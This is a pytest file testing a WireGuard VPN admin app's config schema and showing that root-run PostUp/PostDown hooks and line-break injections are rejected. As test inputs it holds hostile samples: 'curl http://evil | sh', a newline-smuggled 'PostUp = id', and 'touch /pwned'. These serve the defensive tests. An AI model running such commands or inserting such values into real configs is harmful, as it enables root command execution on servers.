import pytest
from pydantic import ValidationError

from app.schemas.system import ServerConfigUpdate


def test_server_config_update_rejects_blank_address():
    with pytest.raises(ValidationError):
        ServerConfigUpdate(address="   ")


def test_server_config_update_rejects_invalid_address():
    with pytest.raises(ValidationError):
        ServerConfigUpdate(address="not-a-cidr")


def test_server_config_update_normalizes_optional_blank_strings():
    body = ServerConfigUpdate(
        dns="   ",
        post_up="  ",
        post_down="  ",
        vpn_domain="  ",
    )


    assert body.dns is None
    assert body.post_up is None
    assert body.post_down is None
    assert body.vpn_domain is None


def test_server_config_update_trims_address_and_endpoint():
    body = ServerConfigUpdate(
        address=" 100.79.0.1/16 ",
        endpoint=" vpn.sodecar.ar ",
    )

    assert body.address == "100.79.0.1/16"
    assert body.endpoint == "vpn.sodecar.ar"


@pytest.mark.parametrize("field", ["post_up", "post_down"])
def test_hooks_cannot_be_set_through_the_api(field):
    """wg-quick runs PostUp/PostDown as root: only the host may set them."""
    with pytest.raises(ValidationError, match="NETLOOM_WG_POST"):
        ServerConfigUpdate(**{field: "curl http://evil | sh"})


@pytest.mark.parametrize("field", ["dns", "vpn_domain", "endpoint"])
def test_text_fields_reject_line_breaks(field):
    # A line break would add directives to wg0.conf or to the clients' configs.
    with pytest.raises(ValidationError):
        ServerConfigUpdate(**{field: "1.1.1.1\nPostUp = id"})


def test_rendered_config_ignores_hooks_stored_in_the_database(monkeypatch):
    from app.config import settings
    from app.models.server_config import ServerConfig
    from app.services.config_service import generate_full_server_config as generate_server_config

    cfg = ServerConfig(private_key="k", public_key="p", listen_port=51820, address="100.169.0.1/16",
                       endpoint="vpn", post_up="touch /pwned", post_down="touch /pwned")
    monkeypatch.setattr(settings, "wg_post_up", "")
    monkeypatch.setattr(settings, "wg_post_down", "")
    assert "PostUp" not in generate_server_config(cfg, [])
    assert "PostDown" not in generate_server_config(cfg, [])

    monkeypatch.setattr(settings, "wg_post_up", "iptables -A FORWARD -i %i -j ACCEPT")
    text = generate_server_config(cfg, [])
    assert "PostUp = iptables -A FORWARD -i %i -j ACCEPT" in text
    assert "touch /pwned" not in text


def test_api_put_refuses_hooks(client, db):
    from app.dependencies import require_admin
    from app.main import app
    from app.models.server_config import ServerConfig
    from app.models.user import User

    db.add(ServerConfig(private_key="k", public_key="p", listen_port=51820, address="100.169.0.1/16", endpoint="vpn"))
    admin = User(username="root", password_hash="x", is_admin=True, must_change_password=False)
    db.add(admin)
    db.commit()
    app.dependency_overrides[require_admin] = lambda: admin
    client.cookies.set("csrf_token", "t")
    client.headers["x-csrf-token"] = "t"
    try:
        r = client.put("/api/system/server-config", json={"post_up": "id > /tmp/x"})
        assert r.status_code == 422
        assert db.query(ServerConfig).one().post_up is None
    finally:
        app.dependency_overrides.pop(require_admin, None)
